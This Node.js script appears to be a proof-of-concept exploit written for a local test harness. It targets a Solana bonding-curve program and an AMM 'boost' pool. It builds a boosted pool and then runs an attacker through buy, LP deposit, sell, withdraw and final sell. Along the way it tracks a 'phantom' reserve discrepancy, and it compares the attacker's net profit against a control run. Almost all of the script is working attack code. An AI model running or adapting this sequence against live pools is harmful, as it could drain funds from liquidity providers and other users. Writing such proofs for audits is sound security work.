// Pass 2: combined deposit-phantom attack vs control. Single attacker: buy base -> deposit LP -> sell base -> withdraw -> sell rest. Net quote P&L.
const { setup, BN, pda, ata, WSOL, PUMP_ID, AMM_ID } = require("./lib");
const { migrateAccounts } = require("./builders");
const { Transaction, SystemProgram } = require("@solana/web3.js");
const spl = require("@solana/spl-token");

function errCode(r) {
  const m = (r.logs || []).join(" ").match(/Error Code: (\w+)/);
  return m ? m[1] : (r.err || "").slice(0, 80);
}

async function buildBoostPool(H) {
  const { pump, amm, K } = H;
  const admin = K.admin, user = K.user;
  const ev = (pid) => H.eventAuthority(pid);
  const T22 = spl.TOKEN_2022_PROGRAM_ID;
  let ix = await amm.methods.setBoostAuthority().accounts({
    admin: admin.publicKey, globalConfig: H.ammGlobalConfig, boostAuthority: admin.publicKey, systemProgram: SystemProgram.programId,
  }).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [admin]);
  ix = await amm.methods.toggleBoost(true).accounts({ admin: admin.publicKey, globalConfig: H.ammGlobalConfig }).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [admin]);
  const c = await H.makeCoin();
  const uAta = await H.ensureAta(user.publicKey, c.mint.publicKey, T22, user);
  const accs = H.v3Accounts(c.mint.publicKey, c.bc, user.publicKey, uAta);
  ix = await pump.methods.buyExactQuoteInV3(new BN("200000000000"), new BN(1), { 0: false }).accounts(accs).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [user]);
  const mig = migrateAccounts(H, c.mint.publicKey, c.bc, user.publicKey);
  const boostAuth = pda([Buffer.from("boost_vault"), mig._pool.toBuffer()], AMM_ID);
  ix = await pump.methods.migrateV2().accounts(mig).remainingAccounts([
    { pubkey: boostAuth, isSigner: false, isWritable: true },
    { pubkey: ata(boostAuth, WSOL, spl.TOKEN_PROGRAM_ID), isSigner: false, isWritable: true },
  ]).instruction();
  await H.send(new Transaction().add(H.cu(1_400_000), ix), [user]);
  const pool = mig._pool;
  ix = await amm.methods.initBoost().accounts({
    pool, globalConfig: H.ammGlobalConfig, creator: K.creator.publicKey, baseMint: c.mint.publicKey, quoteMint: WSOL,
    poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
    boostVaultAuthority: boostAuth, boostVault: ata(boostAuth, WSOL, spl.TOKEN_PROGRAM_ID),
    quoteTokenProgram: spl.TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
    associatedTokenProgram: spl.ASSOCIATED_TOKEN_PROGRAM_ID, eventAuthority: ev(AMM_ID), program: AMM_ID,
  }).instruction();
  await H.send(new Transaction().add(H.cu(), ix), [K.creator]);
  return { c, pool, boostAuth };
}

(async () => {
  const H = await setup();
  const { amm, K } = H;
  const atk = K.attacker, admin = K.admin;
  const ev = (pid) => H.eventAuthority(pid);
  const T22 = spl.TOKEN_2022_PROGRAM_ID;
  const log = (s) => console.log(s);
  await H.ensureAta(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID, admin);

  async function runScenario(withDeposit, label) {
    const { c, pool, boostAuth } = await buildBoostPool(H);
    const lpMint = H.lpMint(pool);
    await H.ensureAta(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID, atk);
    await H.ensureAta(atk.publicKey, c.mint.publicKey, T22, atk);
    await H.ensureAta(atk.publicKey, lpMint, T22, atk);
    const ammAccs = {
      pool, user: atk.publicKey, globalConfig: H.ammGlobalConfig, baseMint: c.mint.publicKey, quoteMint: WSOL,
      userBaseTokenAccount: ata(atk.publicKey, c.mint.publicKey, T22), userQuoteTokenAccount: ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
      poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
      baseTokenProgram: T22, quoteTokenProgram: spl.TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
      userVolumeAccumulator: H.userVolumeAccumulator(AMM_ID, atk.publicKey), feeConfig: H.ammFeeConfig,
      buybackFeeRecipient: ata(K.buybackRecipients[0].publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
      eventAuthority: ev(AMM_ID), program: AMM_ID,
    };
    const depAccs = {
      pool, user: atk.publicKey, globalConfig: H.ammGlobalConfig, baseMint: c.mint.publicKey, quoteMint: WSOL,
      lpMint, userBaseTokenAccount: ata(atk.publicKey, c.mint.publicKey, T22), userQuoteTokenAccount: ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID),
      userPoolTokenAccount: ata(atk.publicKey, lpMint, T22),
      poolBaseTokenAccount: ata(pool, c.mint.publicKey, T22), poolQuoteTokenAccount: ata(pool, WSOL, spl.TOKEN_PROGRAM_ID),
      baseTokenProgram: T22, quoteTokenProgram: spl.TOKEN_PROGRAM_ID, token2022Program: T22,
      associatedTokenProgram: spl.ASSOCIATED_TOKEN_PROGRAM_ID, systemProgram: SystemProgram.programId,
      eventAuthority: ev(AMM_ID), program: AMM_ID,
    };
    const phantom = async () => {
      const ps = await H.poolState(pool);
      const bv = await H.tokenBal(ata(boostAuth, WSOL, spl.TOKEN_PROGRAM_ID));
      return BigInt(ps.virtualQuoteReserves.toString()) + BigInt(ps.creatorFees.toString()) + BigInt(ps.protocolFees.toString()) - bv;
    };
    // fund attacker WSOL 200 SOL
    await H.send(new Transaction().add(SystemProgram.transfer({ fromPubkey: atk.publicKey, toPubkey: ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID), lamports: 200_000_000_000 }), spl.createSyncNativeInstruction(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID))), [atk]);
    const q0 = await H.tokenBal(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
    // buy 50 SOL of base
    let ix = await amm.methods.buyExactQuoteInV2(new BN("50000000000"), new BN(1)).accounts(ammAccs).instruction();
    let r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
    const baseAfterBuy = await H.tokenBal(ata(atk.publicKey, c.mint.publicKey, T22));
    log(`${label} buy50: ok=${r.ok} base=${baseAfterBuy} phantom=${await phantom()}`);
    if (withDeposit) {
      const ps = await H.poolState(pool);
      const poolBase = await H.tokenBal(ata(pool, c.mint.publicKey, T22));
      // deposit LP sized so base cost ~= 90% of attacker base
      const lpAmt = (BigInt(ps.lpSupply.toString()) * baseAfterBuy * 9n) / (poolBase * 10n);
      ix = await amm.methods.deposit(new BN(lpAmt.toString()), new BN("1000000000000000"), new BN("1000000000000")).accounts(depAccs).instruction();
      r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
      log(`${label} deposit lp=${lpAmt}: ok=${r.ok} phantom=${await phantom()} ${r.ok ? "" : errCode(r)}`);
      // sell remaining base
      const remBase = await H.tokenBal(ata(atk.publicKey, c.mint.publicKey, T22));
      ix = await amm.methods.sellV2(new BN(remBase.toString()), new BN(0)).accounts(ammAccs).instruction();
      r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
      log(`${label} sell remaining ${remBase}: ok=${r.ok} phantom=${await phantom()}`);
      // withdraw all LP
      const lpBal = await H.tokenBal(ata(atk.publicKey, lpMint, T22));
      ix = await amm.methods.withdraw(new BN(lpBal.toString()), new BN(0), new BN(0)).accounts(depAccs).instruction();
      r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
      log(`${label} withdraw: ok=${r.ok} phantom=${await phantom()}`);
    }
    // sell all remaining base
    const finalBase = await H.tokenBal(ata(atk.publicKey, c.mint.publicKey, T22));
    if (finalBase > 0n) {
      ix = await amm.methods.sellV2(new BN(finalBase.toString()), new BN(0)).accounts(ammAccs).instruction();
      r = await H.trySend(new Transaction().add(H.cu(), ix), [atk]);
      log(`${label} final sell ${finalBase}: ok=${r.ok}`);
    }
    const q1 = await H.tokenBal(ata(atk.publicKey, WSOL, spl.TOKEN_PROGRAM_ID));
    log(`${label} NET quote P&L: ${q1 - q0} lamports (start ${q0})`);
    return q1 - q0;
  }

  const control = await runScenario(false, "CONTROL");
  const attack = await runScenario(true, "ATTACK ");
  console.log(`RESULT control=${control} attack=${attack} delta=${attack - control}`);
})().catch((e) => { console.error(e); process.exit(1); });
